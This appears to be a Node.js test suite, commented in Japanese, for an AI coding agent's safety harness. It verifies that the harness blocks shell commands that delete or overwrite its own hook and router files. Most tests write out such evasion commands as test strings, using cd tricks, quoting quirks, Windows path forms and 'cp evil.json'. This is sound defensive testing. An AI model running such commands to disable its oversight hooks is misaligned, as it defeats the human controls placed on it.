  for (const command of [stages(300, index => `cd d${index % 40} | cat; `) + 'echo ok', stages(300, index => `cd d${index % 40} & `) + 'ls', stages(300, index => `cd d${index % 40} | cat; `) + `echo x > ${absolute}`]) {
    assert.equal(await timed(command, 'bash'), null, command.slice(-40));
  }
  // 同じ存在する場所への相対の段の cd の繰り返し（apps/sales、apps/sales/apps/sales、… と行き先が積み重なる）・存在しない場所への段の cd も候補が増え、
  // 上限を超えた後の相対パスの書込みは製品のファイルでも止める（止めすぎとして受け入れる）。
  assert.match(await timed(stages(300, () => 'cd apps/sales | cat; ') + 'rm apps/sales/old.txt', 'bash') ?? '', many);
  assert.match(await timed(stages(300, () => 'cd apps\\sales | more & ') + 'del apps\\sales\\old.txt', 'cmd') ?? '', many);
  assert.match(await timed(stages(300, index => `cd nope${index} & `) + 'rm apps/sales/old.txt', 'bash') ?? '', many);
  assert.match(await timed(stages(300, () => 'cd apps/sales | cat; ') + 'rm tools/agent-hook.mjs', 'bash') ?? '', many);
  // 段の cd が少なく上限に届かない時は、和の候補ごとに判定し、製品のファイルへの書込みは通す。
  assert.equal(await timed(stages(3, () => 'cd apps/sales | cat; ') + 'rm apps/sales/old.txt', 'bash'), null);
  // PowerShell のパイプの段も存在しない行き先を外へ伝える（同じ行で後から作るフォルダーのため）。300 段でも上限の印で抑えて 2 秒未満で返し、後ろの書込みは止める。
  for (const command of [stages(300, index => `cd nope${index} | Out-Null; `) + 'Remove-Item tools\\agent-hook.mjs', stages(300, index => `mkdir n${index}; Set-Location n${index} | Out-Null; `) + 'Remove-Item ..\\tools\\agent-hook.mjs']) {
    assert.ok(await timed(command, 'powershell'), command.slice(-50));
  }
});

// 段の外へ存在するフォルダーだけを伝えると、同じ行で作ったフォルダーへの PowerShell のパイプの段の Set-Location の後の
// .. を含む相対パスの書込み・削除が通った（判定の時点ではまだフォルダーが無い）。Windows PowerShell 5.1 では
// `Set-Location C:\Windows | Out-Null; (Get-Location).Path` が C:\Windows で、パイプの段の Set-Location は後ろの場所を本当に動かす。
test('PowerShell のパイプの段の Set-Location は、同じ行で作る（まだ無い）フォルダーへの移動も後ろの場所の候補に入れて止める', async t => {
  const root = await fixture(t);
  const deny = async (command, shell = 'powershell') => assert.match(await productShellDenial(root, command, { cwd: root }, shell) ?? '', /シェルからも/, `${shell}: ${command}`);
  for (const command of [
    'mkdir z; Set-Location z | Out-Null; Remove-Item ..\\tools\\agent-hook.mjs',
    'New-Item -ItemType Directory z | Out-Null; Set-Location z | Out-Null; Remove-Item -LiteralPath ..\\tools\\agent-hook.mjs',
    'mkdir z; cd z | Out-Null; "x" > ..\\tools\\agent-hook.mjs',
    'mkdir z; sl z | Out-Null; Set-Content -Path ..\\harness\\router.json -Value x',
    'mkdir z\\y; Set-Location z | Out-Null; Set-Location y | Out-Null; Remove-Item ..\\..\\tools\\agent-hook.mjs',
  ]) await deny(command);
  // bash の中から呼ぶ PowerShell も、その中のシェルの決まりで扱う。
  await deny('pwsh -Command "mkdir z; Set-Location z | Out-Null; Remove-Item ..\\tools\\agent-hook.mjs"', 'bash');
  // 元の場所からの書込みは今までどおり止める（和）。
  await deny('mkdir z; Set-Location z | Out-Null; Remove-Item tools\\agent-hook.mjs');
  // bash のパイプの段の cd も、行き先を和に入れて止める。bash の既定では rm は元の場所で走るが、
  // shopt -s lastpipe・zsh・ksh では最後の段の cd が後ろに効くため、シェルの設定に関係なく強めに倒す。元の場所からの安全装置への書込みも止める。
  await deny('mkdir z; cd z | cat; rm ../tools/agent-hook.mjs', 'bash');
  await deny('mkdir z; cd z | cat; rm tools/agent-hook.mjs', 'bash');
});

// 存在の絞り込みが、PowerShell のパイプの段の中の { } ブロック（cd のコマンド自身は detached でない）と、
// zsh・ksh・lastpipe の最後の段の cd で、同じ行で作るまだ無いフォルダーを取りこぼした。行き先は存在に関係なく和として外へ伝えて止める。
// PowerShell 5.1 では & { } ・. { } ・ForEach-Object { } ・% { } の中の Set-Location も後ろの場所を動かす。
test('段の中のブロックや最後の段の cd も、まだ無いフォルダーへの移動を後ろの場所の候補に入れて止める', async t => {
  const root = await fixture(t);
  const deny = async (command, shell) => assert.match(await productShellDenial(root, command, { cwd: root }, shell) ?? '', /シェルからも/, `${shell}: ${command}`);
  for (const command of [
    'mkdir z; & { Set-Location z } | Out-Null; Remove-Item ..\\tools\\agent-hook.mjs',
    'mkdir z; & { sl z } | Out-Null; "x" > ..\\tools\\agent-hook.mjs',
    'mkdir z; & { Set-Location z; } | Out-Null; Set-Content -Path ..\\harness\\router.json -Value x',
    'mkdir z; . { Set-Location z } | Out-Null; Remove-Item ..\\tools\\agent-hook.mjs',
    'mkdir z; 1 | ForEach-Object { Set-Location z }; Remove-Item ..\\tools\\agent-hook.mjs',
    'mkdir z; 1 | % { Set-Location z }; Remove-Item ..\\tools\\agent-hook.mjs',
  ]) await deny(command, 'powershell');
  for (const command of [
    'pwsh -Command "mkdir z; & { Set-Location z } | Out-Null; Remove-Item ..\\tools\\agent-hook.mjs"',
    'mkdir z; zsh -c "true | cd z; rm ../tools/agent-hook.mjs"',
    'mkdir z; ksh -c "true | cd z; rm ../tools/agent-hook.mjs"',
    'shopt -s lastpipe; mkdir z; true | cd z; rm ../tools/agent-hook.mjs',
  ]) await deny(command, 'bash');
  // 和なので、元の場所から見て製品のファイルへの書込みは今までどおり通す。
  assert.equal(await productShellDenial(root, 'mkdir z; & { Set-Location z } | Out-Null; Remove-Item z\\old.txt', { cwd: root }, 'powershell'), null);
  assert.equal(await productShellDenial(root, 'mkdir z; true | cd z; rm z/old.txt', { cwd: root }, 'bash'), null);
});

// 場所の候補が多すぎる印（TOO_MANY_PLACES、Symbol）の後の書込みの無いスクリプトで、保護対象のフォルダーの中かを確かめる処理に
// 印がそのまま渡り、TypeError（paths[0] が symbol）で例外になっていた（hook では例外文がそのまま出る deny になり止めすぎる）。
// 書込みの無いスクリプトは止めず、書込みのあるスクリプトは今までどおり多すぎる理由で止める。d0〜d39 は存在するフォルダー。
test('場所の候補が多すぎる印の後の、書込みの無いスクリプトは例外にせず通し、書込みのあるスクリプトは止める', async t => {
  const root = await fixture(t);
  for (let index = 0; index < 40; index += 1) await mkdir(join(root, `d${index}`), { recursive: true });
  const stages = (count, each) => Array.from({ length: count }, (_, index) => each(index)).join('');
  const many = /場所の候補.*多すぎる/;
  // シェルごとの段の形。相対の cd dN は段ごとに候補が倍になる（d0、d0/d1、… の組合せ）ので、5 段で 32、6 段で 64 となり上限（32）を超えて印が付く。
  // 印が付く最初の 6 段と、多数の 32・33・40 段。
  const prefixes = [];
  for (const count of [6, 32, 33, 40]) {
    prefixes.push(['bash', stages(count, index => `cd d${index} | cat; `)]);
    prefixes.push(['bash', stages(count, index => `cd d${index} & `)]);
    prefixes.push(['powershell', stages(count, index => `cd d${index} | Out-Null; `)]);
    prefixes.push(['cmd', stages(count, index => `cd d${index} | more & `)]);
  }
  const reading = ['node -e "console.log(1)"', 'python -c "print(1)"'];
  const writing = ['node -e "require(\'fs\').writeFileSync(\'x\',\'\')"', 'python -c "open(\'x\',\'w\').write(\'\')"'];
  for (const [shell, prefix] of prefixes) {
    const label = `${shell} ${prefix.slice(0, 24)}…（${prefix.length} 文字）`;
    // 書込みの無いスクリプトは例外にならず、止めない。
    for (const script of reading) assert.equal(await productShellDenial(root, prefix + script, {}, shell), null, `${label} ${script}`);
    // 書込みのあるスクリプトは、場所を確かめられないので多すぎる理由で止める。
    for (const script of writing) assert.match(await productShellDenial(root, prefix + script, {}, shell) ?? '', many, `${label} ${script}`);
  }
});

// 存在しないフォルダーへの cd は失敗して元の場所に留まる（bash の `cd nope; rm …` は元の場所で rm が走る）のに、
// 行き先だけを場所の候補にしていたため、最上位の安全装置の削除を通していた。存在するフォルダーと確かめられない行き先では元の場所も候補にする
// （command-policy の locator と同じ考え方）。nope は存在しない場所、apps は存在するフォルダー（apps/tools は保護対象でない）。
test('存在しないフォルダーへの cd の後の、元の場所の安全装置への書込み・削除を止める（bash・PowerShell・cmd）', async t => {
  const root = await fixture(t);
  const deny = async (command, shell) => assert.match(await productShellDenial(root, command, { cwd: root }, shell) ?? '', /シェルからも/, `${shell}: ${command}`);
  for (const command of ['cd nope; rm tools/agent-hook.mjs', 'cd nope\nrm tools/agent-hook.mjs', 'cd nope || rm tools/agent-hook.mjs', 'cd nope; echo x > harness/router.json',
    'pushd nope; rm tools/agent-hook.mjs', 'cd nope; cd x; rm tools/agent-hook.mjs', 'cd nope && true; rm tools/agent-hook.mjs']) await deny(command, 'bash');
  for (const command of ['Set-Location nope; Remove-Item tools\\agent-hook.mjs', 'cd nope; Remove-Item tools\\agent-hook.mjs', 'Set-Location nope\nRemove-Item tools\\agent-hook.mjs']) await deny(command, 'powershell');
  for (const command of ['cd nope & del tools\\agent-hook.mjs', 'cd nope || del tools\\agent-hook.mjs', 'cd /d nope & del tools\\agent-hook.mjs']) await deny(command, 'cmd');
  // bash の ( ) の中でも cd nope は失敗し、同じ ( ) の中の rm は元の場所で走る（安全装置を消す）ので止める。
  await deny('(cd nope; rm tools/agent-hook.mjs)', 'bash');
});

// `cd nope && rm …` は cd が失敗すれば rm は走らないが、区切りを見分けずに止める（止めすぎ。command-policy の locator と同じ扱い）。
test('cd nope && rm tools/agent-hook.mjs は止めすぎとして止める（command-policy と同じ）', async t => {
  const root = await fixture(t);
  assert.match(await productShellDenial(root, 'cd nope && rm tools/agent-hook.mjs', { cwd: root }, 'bash') ?? '', /シェルからも/);
});

test('存在するフォルダーへの cd の後・製品のファイルへの書込みは止めない', async t => {
  const root = await fixture(t);
  await mkdir(join(root, 'apps'), { recursive: true });
  for (const [command, shell] of [['cd apps; rm tools/agent-hook.mjs', 'bash'], ['cd nope; rm old.txt', 'bash'], ['mkdir z; cd z; rm old.txt', 'bash'],
    ['Set-Location apps; Remove-Item old.txt', 'powershell'], ['cd apps & del old.txt', 'cmd'], ['(cd nope); rm old.txt', 'bash'], ['Set-Location apps; Remove-Item tools\\agent-hook.mjs', 'powershell']]) {
    assert.equal(await productShellDenial(root, command, { cwd: root }, shell), null, `${shell}: ${command}`);
  }
  // 確かめ手を渡すと、それで存在を判定する（hook は command-policy と同じ確かめ手を渡す）。apps を無いものとして扱えば元の場所でも拾う。
  assert.match(await productShellDenial(root, 'cd apps; rm tools/agent-hook.mjs', { cwd: root }, 'bash', { isDirectory: () => false }) ?? '', /シェルからも/);
  assert.equal(await productShellDenial(root, 'cd nope; rm tools/agent-hook.mjs', { cwd: root }, 'bash', { isDirectory: () => true }), null);
});

// 存在しない cd が続くと候補が増える（nope、nope/nope、… と元の場所）。上限（32）でまとめ、2 秒未満で返す。
test('速さ: 存在しない cd を 40 個並べた後の書込みも 2 秒未満で返る', async t => {
  const root = await fixture(t);
  for (const [shell, command] of [['bash', 'cd nope; '.repeat(40) + 'rm old.txt'], ['bash', Array.from({ length: 40 }, (_, index) => `cd nope${index}; `).join('') + 'rm old.txt'],
    ['powershell', 'Set-Location nope; '.repeat(40) + 'Remove-Item old.txt'], ['cmd', 'cd nope & '.repeat(40) + 'del old.txt']]) {
    const started = performance.now();
    await productShellDenial(root, command, { cwd: root }, shell);
    const elapsed = performance.now() - started;
    t.diagnostic(`${shell} ${command.length} 文字: ${Math.round(elapsed)}ms`);
    assert.ok(elapsed < 2000, `${shell}: ${command.slice(0, 40)}… ${Math.round(elapsed)}ms`);
  }
});

// cd の行き先の読み違い（PowerShell の値を取る旗、cmd・PowerShell の空白の無い cd、Git Bash の /c/…）で、保護されたファイルの削除を通していた。
// 作業フォルダーは apps/x（その下に保護対象は無い）。cd で最上位へ戻った後の harness/router.json の削除を止める。
test('値を取る旗・空白の無い cd で最上位へ戻った後の、安全装置の削除を止める', async t => {
  const root = await fixture(t);
  await mkdir(join(root, 'apps/x'), { recursive: true });
  const input = { cwd: join(root, 'apps/x') };
  const deny = async (command, shell) => assert.match(await productShellDenial(root, command, input, shell) ?? '', /シェルからも/, `${shell}: ${command}`);
  for (const command of ['Set-Location -ErrorAction Ignore ..\\..; Remove-Item harness/router.json', 'cd..; cd..; Remove-Item harness/router.json', 'Push-Location -StackName s ..\\..; Remove-Item harness\\router.json',
    'cd -ea 0 ..\\..; Remove-Item harness\\router.json', 'Set-Location -Path:..\\.. -ErrorAction Stop; Remove-Item harness\\router.json']) await deny(command, 'powershell');
  for (const command of ['cd.. & cd.. & del harness\\router.json', 'cd..\\.. & del harness\\router.json', 'cd/d ..\\.. & del harness\\router.json']) await deny(command, 'cmd');
  // 失敗して動かない Set-Location（表に無い旗）の後は、元の場所でも拾う（最上位から無害な場所へ移ったつもりの削除）。
  assert.match(await productShellDenial(root, 'Set-Location -WhatIf apps\\x; Remove-Item harness\\router.json', { cwd: root }, 'powershell') ?? '', /シェルからも/);
  // 止めすぎない: 製品のファイルの削除・表にある旗の後の移動先での削除は通す。bash の cd.. は場所を動かさない。
  for (const [command, shell] of [['Set-Location -ErrorAction Ignore ..; Remove-Item old.txt', 'powershell'], ['cd..; Remove-Item old.txt', 'powershell'], ['cd.. & del old.txt', 'cmd'],
    ['cd..; cd..; rm harness/router.json', 'bash']]) {
    assert.equal(await productShellDenial(root, command, input, shell), null, `${shell}: ${command}`);
  }
});

test('win32 の bash の /c/… で書いた cd・削除先を C:/… と読み、安全装置の削除を止める（linux では読み替えない）',
  { skip: process.platform !== 'win32' && 'ドライブのある場所は Windows でだけ作れる（/c/… の読み替え自体は shell-parse.test.mjs で全 OS で試す）' }, async t => {
  const root = await fixture(t);
  await mkdir(join(root, 'apps/x'), { recursive: true });
  const input = { cwd: join(root, 'apps/x') };
  const drive = root.replace(/^([A-Za-z]):/, (_, letter) => `/${letter.toLowerCase()}`).replaceAll('\\', '/');
  const win32 = { hostPlatform: 'win32' }, linux = { hostPlatform: 'linux' };
  for (const command of [`cd ${drive} && rm harness/router.json`, `rm ${drive}/harness/router.json`, `cd /cygdrive${drive}; rm harness/router.json`, `echo x > ${drive}/tools/agent-hook.mjs`]) {
    assert.match(await productShellDenial(root, command, input, 'bash', win32) ?? '', /シェルからも/, command);
  }
  // 既定（process.platform）は win32 なので同じく止める。
  assert.match(await productShellDenial(root, `rm ${drive}/harness/router.json`, input, 'bash') ?? '', /シェルからも/);
  // linux として読むと /c/… は今のドライブの \c\… で、案件の外（保護対象ではない）。製品のファイルの削除は通す。
  assert.equal(await productShellDenial(root, `cd ${drive} && rm harness/router.json`, input, 'bash', linux), null);
  assert.equal(await productShellDenial(root, `cd ${drive}/apps/x && rm old.txt`, input, 'bash', win32), null);
});

test('win32 の bash の cd /cygdrive/…（Git Bash の既定では失敗する）の後は元の場所でも拾い、/cygdrive/… の書込み先は読み替えた場所でも拾う',
  { skip: process.platform !== 'win32' && 'ドライブのある場所は Windows でだけ作れる（読み方自体は shell-parse.test.mjs で全 OS で試す）' }, async t => {
  const root = await fixture(t);
  await mkdir(join(root, 'apps/x'), { recursive: true });
  const drive = root.replace(/^([A-Za-z]):/, (_, letter) => `/${letter.toLowerCase()}`).replaceAll('\\', '/');
  const win32 = { hostPlatform: 'win32' };
  // 最上位から無害な apps/x へ移ったつもりの削除（cd が失敗すれば最上位の安全装置を消す）。
  for (const command of [`cd /cygdrive${drive}/apps/x; rm harness/router.json`, `cd /cygdrive${drive}/apps/x && rm harness/router.json`, `pushd /cygdrive${drive}/apps/x; echo x > tools/agent-hook.mjs`]) {
    assert.match(await productShellDenial(root, command, { cwd: root }, 'bash', win32) ?? '', /シェルからも/, command);
  }
  // /cygdrive/… で書いた書込み先（読み替えた場所が安全装置）。
  for (const command of [`rm /cygdrive${drive}/harness/router.json`, `echo x > /cygdrive${drive}/tools/agent-hook.mjs`, `cp evil.json /cygdrive${drive}/harness/router.json`]) {
    assert.match(await productShellDenial(root, command, { cwd: join(root, 'apps/x') }, 'bash', win32) ?? '', /シェルからも/, command);
  }
  // 止めすぎない: /c/… で apps/x へ移った後の削除と、/cygdrive/… の製品のファイルの削除は通す。
  assert.equal(await productShellDenial(root, `cd ${drive}/apps/x; rm harness/router.json`, { cwd: root }, 'bash', win32), null);
  assert.equal(await productShellDenial(root, `rm /cygdrive${drive}/apps/x/old.txt`, { cwd: root }, 'bash', win32), null);
});

test('Set-Location の -StackName と行き先・cmd の /d に続けた行き先・win32 の bash の xcopy の /y で、安全装置の書込みを止める', async t => {
  const root = await fixture(t);
  await mkdir(join(root, 'apps/x'), { recursive: true });
  const deny = async (command, shell, cwd, options) => assert.match(await productShellDenial(root, command, { cwd }, shell, options) ?? '', /シェルからも/, `${shell}: ${command}`);
  // 中-2: Set-Location 系の -StackName と行き先は失敗して動かない（最上位に留まる）。
  for (const command of ['Set-Location -StackName s apps\\x; Remove-Item harness\\router.json', 'sl -s s apps\\x; Remove-Item harness\\router.json', 'cd -StackName s apps\\x; Remove-Item harness\\router.json',
    'Set-Location -StackName s -Path apps\\x; Remove-Item harness\\router.json']) await deny(command, 'powershell', root);
  // 中-3: cmd の cd /d..\.. は 2 つ上（最上位）へ移る。
  for (const command of ['cd /d..\\.. & del harness\\router.json', 'cd/d..\\.. & del harness\\router.json', 'cd /D"..\\.." & del harness\\router.json', 'chdir/d.. & chdir/d.. & del harness\\router.json']) {
    await deny(command, 'cmd', join(root, 'apps/x'));
  }
  // 低-4: win32 の bash でも xcopy の /y は切り替え（Y:/ と読まない）。どの OS でも hostPlatform を差し替えて試す。
  for (const command of ['xcopy evil.json harness/router.json /y', 'xcopy evil.json harness/router.json /y /e', 'xcopy /y evil.json harness/router.json']) await deny(command, 'bash', root, { hostPlatform: 'win32' });
  await deny('xcopy evil.json harness/router.json /y', 'bash', root, { hostPlatform: 'linux' });
  // 止めすぎない: Push-Location は -StackName と行き先を並べても移る。cmd の /d と離した apps\x への移動の後の製品のファイルの削除は通す。
  assert.equal(await productShellDenial(root, 'Push-Location -StackName s apps\\x; Remove-Item harness\\router.json', { cwd: root }, 'powershell'), null);
  assert.equal(await productShellDenial(root, 'cd /d..\\.. & del old.txt', { cwd: join(root, 'apps/x') }, 'cmd'), null);
  assert.equal(await productShellDenial(root, 'xcopy evil.json apps/x/ /y', { cwd: root }, 'bash', { hostPlatform: 'win32' }), null);
});

test('cmd の pushd の /d・2 つ目の /d・行き先の後ろの /d（失敗して動かない）の後は、元の場所の安全装置の削除も止める', async t => {
  const root = await fixture(t);
  await mkdir(join(root, 'apps/x'), { recursive: true });
  const deny = async (command, cwd) => assert.match(await productShellDenial(root, command, { cwd }, 'cmd') ?? '', /シェルからも/, command);
  // 最上位から上へ（か無害な apps\x へ）移ったつもりの削除。cmd では失敗して最上位に留まり、最上位の安全装置を消す。
  for (const command of ['pushd/d.. & del harness\\router.json', 'pushd /d.. & del harness\\router.json', 'pushd /dapps\\x & del harness\\router.json', 'pushd /d apps\\x & del harness\\router.json',
    'cd /d/d apps\\x & del harness\\router.json', 'cd /d /D.. & del harness\\router.json', 'cd /D.. /d & del harness\\router.json', 'chdir /d /D.. & del harness\\router.json',
    'pushd/d..\ndel harness\\router.json']) {
    await deny(command, root);
  }
  // 止めすぎない: cd の最初の /d での apps\x への移動と、/d の無い pushd の後の削除は、移った先（保護対象は無い）として通す。
  for (const command of ['cd /d apps\\x & del harness\\router.json', 'cd /dapps\\x & del harness\\router.json', 'cd/d apps\\x & del harness\\router.json', 'pushd apps\\x & del harness\\router.json']) {
    assert.equal(await productShellDenial(root, command, { cwd: root }, 'cmd'), null, command);
  }
});

test('cmd の動詞の直後が引用符の cd・行き先の後ろに語が残る cd（失敗して動かない）の後は、元の場所の安全装置の削除も止める', async t => {
  const root = await fixture(t);
  await mkdir(join(root, 'apps/x'), { recursive: true });
  const deny = async (command, cwd) => assert.match(await productShellDenial(root, command, { cwd }, 'cmd') ?? '', /シェルからも/, command);
  // 最上位から上へ（か無害な apps\x へ）移ったつもりの削除。cmd では失敗して最上位に留まり、最上位の安全装置を消す（2026-11-08 手元の cmd で観測）。
  for (const form of ['cd"..\\.."', 'cd".."', 'chdir"..\\.."', 'pushd".."', 'cd"\\"', 'cd"/d.."', 'cd"/dapps\\x"', 'cd".\\apps\\x"',
    'cd /d.. extra', 'cd/d.. extra', 'cd /dapps\\x extra', 'cd /d ..\\.. extra', 'cd apps\\x extra', 'pushd apps\\x extra']) {
    for (const command of [`${form} & del harness\\router.json`, `${form}\ndel harness\\router.json`]) await deny(command, root);
  }
  // 止めすぎない: /d の後ろの引用符・リダイレクトの後の apps\x への移動の後の削除は、移った先（保護対象は無い）として通す。
  for (const command of ['cd/d"apps\\x" & del harness\\router.json', 'cd apps\\x >nul & del harness\\router.json', 'cd "apps\\x" & del harness\\router.json']) {
    assert.equal(await productShellDenial(root, command, { cwd: root }, 'cmd'), null, command);
  }
});

test('引用符・^ を動詞に掛けた cmd の cd と、引用符で始まる PowerShell の最初の語（場所は動かない）の後は、元の場所の安全装置の削除を止める', async t => {
  const root = await fixture(t);
  await mkdir(join(root, 'apps/x'), { recursive: true });
  const deny = async (command, shell) => assert.match(await productShellDenial(root, command, { cwd: root }, shell) ?? '', /シェルからも/, `${shell}: ${command}`);
  // 最上位から上へ（か無害な apps\x へ）移ったつもりの削除。実機では動かず、最上位の安全装置を消す（2026-11-08 手元の cmd と Windows PowerShell 5.1 で観測）。
  for (const form of ['"cd.."', '"cd..\\.."', '"cd.\\apps\\x"', 'c"d".\\apps\\x', '"c"d.\\apps\\x', '"cd.\\apps"\\x', 'c""d.\\apps\\x', 'c^d".\\apps\\x"', 'c"d"..\\..', 'c^d"..\\.."', '"cd.."\\..']) {
    for (const command of [`${form} & del harness\\router.json`, `${form}\ndel harness\\router.json`]) await deny(command, 'cmd');
  }
  for (const form of ['"cd.."', "'cd..'", '"cd\\"', "'cd\\'", '"cd..\\.."', '$x = "cd.."']) {
    for (const command of [`${form}; del harness\\router.json`, `${form}\ndel harness\\router.json`]) await deny(command, 'powershell');
  }
  // 止めすぎない: 実機で移る形（cmd の cd/d"apps\x"・cd.\apps\x、PowerShell の & "cd.\apps\x"・cd".."）の後の削除は、移った先（保護対象は無い）として通す。
  for (const [command, shell] of [['cd/d"apps\\x" & del harness\\router.json', 'cmd'], ['cd.\\apps\\x & del harness\\router.json', 'cmd'], ['& "Set-Location" apps\\x; del harness\\router.json', 'powershell'],
    ['& "cd.."; del harness\\router.json', 'powershell'], ['cd".."; del harness\\router.json', 'powershell']]) {
    assert.equal(await productShellDenial(root, command, { cwd: root }, shell), null, `${shell}: ${command}`);
  }
});

test('作業ログは相対パスだけを受け付け、秘密情報や空の要約を残さない', async t => {
  const root = await fixture(t);
  await assert.rejects(appendWorkLog(root, { summary: '' }), /1〜500文字/);
  await assert.rejects(appendWorkLog(root, { summary: '変更', files: [resolve(root, 'apps/a.tsx')] }), /相対パス/);
  await assert.rejects(appendWorkLog(root, { summary: '変更', files: ['../outside.md'] }), /inside the repository/);
  await assert.rejects(appendWorkLog(root, { summary: 'token=dapi0123456789abcdef0123' }), /secret/i);
  const entry = await appendWorkLog(root, { summary: '列幅を120pxから160pxへ変更。画面で確認', files: ['apps/sales/src/SalesTable.tsx'] });
  assert.match(entry.line, /^- \d{4}-\d{2}-\d{2} \d{2}:\d{2} UTC 列幅を120pxから160pxへ変更。画面で確認（`apps\/sales\/src\/SalesTable\.tsx`）$/);
  assert.ok(riskyPath('resources/app.yml') && riskyPath('apps/sales/package.json') && riskyPath('src/sql/create.sql') && riskyPath('apps/sales/server/auth/token.ts'));
  assert.ok(!riskyPath('apps/sales/src/SalesTable.tsx') && !riskyPath('apps/sales/src/theme.css'));
});

test('廃止した届け出のコマンドと指定は、理由を示して拒否する', async t => {
  const root = await fixture(t);
  const result = spawnSync(process.execPath, ['tools/harness.mjs', 'change', 'record', '--file', 'work/changes-input.json'], { cwd: root, encoding: 'utf8' });
  assert.notEqual(result.status, 0);
  assert.match(result.stderr, /廃止/);
});

test('画面の承認待ちの間も画面の試作taskは進められるが、完了にはできない', async t => {
  const root = await fixture(t);
  await put(root, 'docs/product/requirements/demo.md', '# 要件\n');
  await put(root, 'docs/product/architecture/demo.md', '# 設計\n');
  const session = gate => '---\nid: S-1\ntitle: demo\nstatus: active\nintent: mock-ui\nprovider: claude\nphase: mock\ngate: ' + gate + '\ngate_status: pending\nrequirement: docs/product/requirements/demo.md\narchitecture: docs/product/architecture/demo.md\nplan: unassigned\nupdated: 2026-09-26T00:00:00Z\n---\n\n# 作業セッション\n';
  await put(root, 'work/sessions/S-1.md', session('ui-mock'));
  let task = await createTask(root, { id: 'UI-01', session: 'S-1', title: '一覧画面の試作', done_when: '配置の相談ができる' });
  for (const status of ['ready', 'running', 'verifying']) task = await updateTask(root, { id: task.id, status, expected_revision: task.revision, summary: status });
  await assert.rejects(updateTask(root, { id: task.id, status: 'done', expected_revision: task.revision, summary: 'done' }), /保留中/);
  await assert.rejects(updateTask(root, { id: task.id, status: 'running', expected_revision: task.revision, summary: 'x', change_id: 'CR-01' }), /廃止/);
  // 作るものの決定（product-intent）の保留中は、実装を進めない。
  await put(root, 'work/sessions/S-1.md', session('product-intent'));
  let other = await createTask(root, { id: 'APP-01', session: 'S-1', title: '実装', done_when: '保存できる' });
  other = await updateTask(root, { id: other.id, status: 'ready', expected_revision: other.revision, summary: 'ready' });
  await assert.rejects(updateTask(root, { id: other.id, status: 'running', expected_revision: other.revision, summary: 'running' }), /保留中/);
});

test('task noteは状態を変えず、古い版や範囲の変更を拒否する', async t => {
  const root = await fixture(t);
  await put(root, 'docs/product/requirements/demo.md', '# 要件\n');
  await put(root, 'docs/product/architecture/demo.md', '# 設計\n');
  await put(root, 'work/sessions/S-1.md', '---\nid: S-1\ntitle: demo\nstatus: active\nintent: build\nprovider: claude\nphase: implement\ngate_status: approved\nrequirement: docs/product/requirements/demo.md\narchitecture: docs/product/architecture/demo.md\nplan: unassigned\nupdated: 2026-09-26T00:00:00Z\n---\n\n# Session\n');
  let task = await createTask(root, { id: 'APP-01', session: 'S-1', title: '保存', done_when: '保存を確認する' });
  for (const status of ['ready', 'running']) task = await updateTask(root, { id: task.id, status, expected_revision: task.revision, summary: status });
  const options = { id: task.id, expected_revision: task.revision, summary: '途中成果' };
  await assert.rejects(noteTask(root, { ...options, done_when: 'weaker' }), /cannot change/);
  const after = await noteTask(root, options);
  assert.equal(after.status, 'running');
  await assert.rejects(noteTask(root, options), /revision/);
  assert.equal((await listTasks(root, { id: 'APP-01' }))[0].status, 'running');
});

test('入口文書は単独のcontextコマンドを案内し、npmラッパーや届け出を案内しない', async () => {
  for (const path of ['AGENTS.md', '.github/copilot-instructions.md', 'harness/skills/orchestrate-work/SKILL.md']) {
    const text = await readFile(join(repository, path), 'utf8');
    assert.match(text, /node tools\/harness\.mjs context/, path);
    assert.doesNotMatch(text, /npm run (?:harness:context|session:start|harness:route)/, path);
    assert.doesNotMatch(text, /change record/, path);
  }
});

test('判定部品の内部エラーは、ハーネス本体では警告して続行し、開発中プロジェクトでは拒否する', async t => {
  const root = await fixture(t, { product: false });
  const path = join(root, 'tools/lib/edit-records.mjs');
  const source = await readFile(path, 'utf8');
  const broken = source.replace("if (!EDIT_TOOL.test(tool) || !await isProduct(root)) return null;\n  for (const target", "if (!EDIT_TOOL.test(tool) || !await isProduct(root)) return missingHelper();\n  for (const target");
  assert.notEqual(broken, source);
  await writeFile(path, broken);
  const read = { tool_name: 'Read', tool_input: { file_path: 'README.md' } };
  const run = () => spawnSync(process.execPath, [join(root, 'tools/agent-hook.mjs'), 'policy', '--provider', 'claude'], { cwd: root, input: JSON.stringify({ session_id: 'h', ...read }), encoding: 'utf8', env: { ...process.env, HARNESS_LOOP_ID: '', HARNESS_SESSION_ID: '' } });
  let result = run();
  assert.equal(result.status, 0);
  assert.doesNotMatch(result.stdout, /deny/);
  assert.match(result.stderr, /続行/);
  // 危険な操作の拒否は内部エラーと関係なく働く。
  assert.ok(denied(hook(root, 'claude', 'policy', shellPayload('claude', 'databricks bundle deploy -t prod'))));
  await put(root, 'product.config.json', { name: 'demo' });
  result = run();
  assert.match(result.stdout, /deny/);
});

test('両providerのhook設定が、発言・編集・シェル・終了のすべてで呼ばれる', async () => {
  const copilot = JSON.parse(await readFile(join(repository, '.github/hooks/harness.json'), 'utf8'));
  assert.ok(copilot.hooks.userPromptSubmitted.some(h => h.bash.includes(' route ')));
  assert.ok(copilot.hooks.agentStop.some(h => h.bash.includes(' stop ')));
  for (const h of copilot.hooks.preToolUse) for (const name of ['edit', 'create', 'apply_patch', 'multi_replace_string_in_file', 'bash']) assert.ok(h.matcher === undefined || new RegExp(h.matcher).test(name));
  const claude = JSON.parse(await readFile(join(repository, '.claude/settings.json'), 'utf8'));
  for (const name of ['Edit', 'MultiEdit', 'Write', 'NotebookEdit', 'Bash']) assert.ok(claude.hooks.PreToolUse.some(h => h.matcher === undefined || h.matcher === '*' || new RegExp(h.matcher).test(name)));
  assert.ok(claude.hooks.Stop.some(entry => entry.hooks.some(h => h.command.includes(' stop '))));
});

// ---- シェルでの改名・移動・一括置換もGitの差分から数え、3件を超える変更は、開いている作業記録があればそこへの記録を求める ----
// 記録の後の停止は stop_hook_active なしで呼ぶ（付けると記録の有無に関係なく通り、解除を確かめられないため）。
const gitAvailable = spawnSync('git', ['--version'], { encoding: 'utf8' }).status === 0;
const needsGit = { skip: gitAvailable ? false : 'git がありません' };
const gitEnv = () => Object.fromEntries(Object.entries(process.env).filter(([key]) => !/^GIT_(?:DIR|WORK_TREE|INDEX_FILE)$/i.test(key)));
function git(root, ...args) {
  const result = spawnSync('git', ['-C', root, ...args], { encoding: 'utf8', env: gitEnv() });
  assert.equal(result.status, 0, result.stderr);
  return result.stdout;
}
async function gitInit(directory) {
  git(directory, 'init', '-q');
